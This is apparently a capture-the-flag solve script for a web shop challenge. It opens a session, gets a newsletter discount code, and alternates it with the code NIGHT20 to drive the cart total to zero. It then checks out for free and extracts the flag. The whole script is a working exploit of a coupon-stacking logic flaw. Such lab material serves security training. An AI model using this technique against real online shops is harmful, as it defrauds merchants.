#!/bin/sh
[ -n "${BASH_VERSION:-}" ] || exec bash "$0" "$@"
set -euo pipefail

BASE_URL="${1:-http://127.0.0.1}"
WORK_DIR="${TMPDIR:-/tmp}/ble-solve-$$"
COOKIE_JAR="$WORK_DIR/cookies.txt"
RUN_ID="$$_$(date +%s)"
trap 'rm -rf "$WORK_DIR"' EXIT
mkdir -p "$WORK_DIR"

json_path() {
  python3 -c 'import json,sys
value=json.load(sys.stdin)
for key in sys.argv[1].split("."): value=value[key]
print(value)' "$1"
}

post() {
  local path="$1"
  local body="$2"
  local output="$3"
  curl -fsS -b "$COOKIE_JAR" -H 'Content-Type: application/json' \
    --data "$body" "$BASE_URL$path" > "$output"
}

echo "[*] Target: $BASE_URL"
echo "[*] Opening a fresh shopping session"
curl -fsS -c "$COOKIE_JAR" "$BASE_URL/api/session" > "$WORK_DIR/session.json"

echo "[*] Adding The Midnight Collection to the bag"
post /api/cart/items '{"productId":"midnight-vault"}' "$WORK_DIR/add.json"

echo "[*] Subscribing to the newsletter"
post /api/newsletter "{\"email\":\"collector-$RUN_ID@example.test\"}" "$WORK_DIR/newsletter.json"
NEWS_CODE="$(json_path code < "$WORK_DIR/newsletter.json")"
echo "[+] Newsletter code: $NEWS_CODE"

echo "[*] Alternating promotion codes"
codes=(NIGHT20 "$NEWS_CODE" NIGHT20 "$NEWS_CODE")
step=0
for code in "${codes[@]}"; do
  step=$((step + 1))
  post /api/cart/coupon "{\"code\":\"$code\"}" "$WORK_DIR/coupon-$step.json"
  total="$(json_path cart.total < "$WORK_DIR/coupon-$step.json")"
  printf '[+] %-8s applied — cart total: €%d.%02d\n' "$code" "$((total / 100))" "$((total % 100))"
done

curl -fsS -b "$COOKIE_JAR" "$BASE_URL/api/cart" > "$WORK_DIR/cart.json"
TOTAL="$(json_path cart.total < "$WORK_DIR/cart.json")"
if (( TOTAL != 0 )); then
  echo "[-] The promotion sequence did not reduce the cart to €0.00." >&2
  exit 1
fi

echo "[*] Completing the free order"
post /api/checkout '{}' "$WORK_DIR/checkout.json"
FLAG="$(json_path receipt.flag < "$WORK_DIR/checkout.json")"
if [[ ! "$FLAG" =~ ^INTIGRITI\{[0-9a-fA-F-]{36}\}$ ]]; then
  echo "[-] Checkout did not return a valid flag." >&2
  exit 1
fi
echo "[+] Flag: $FLAG"
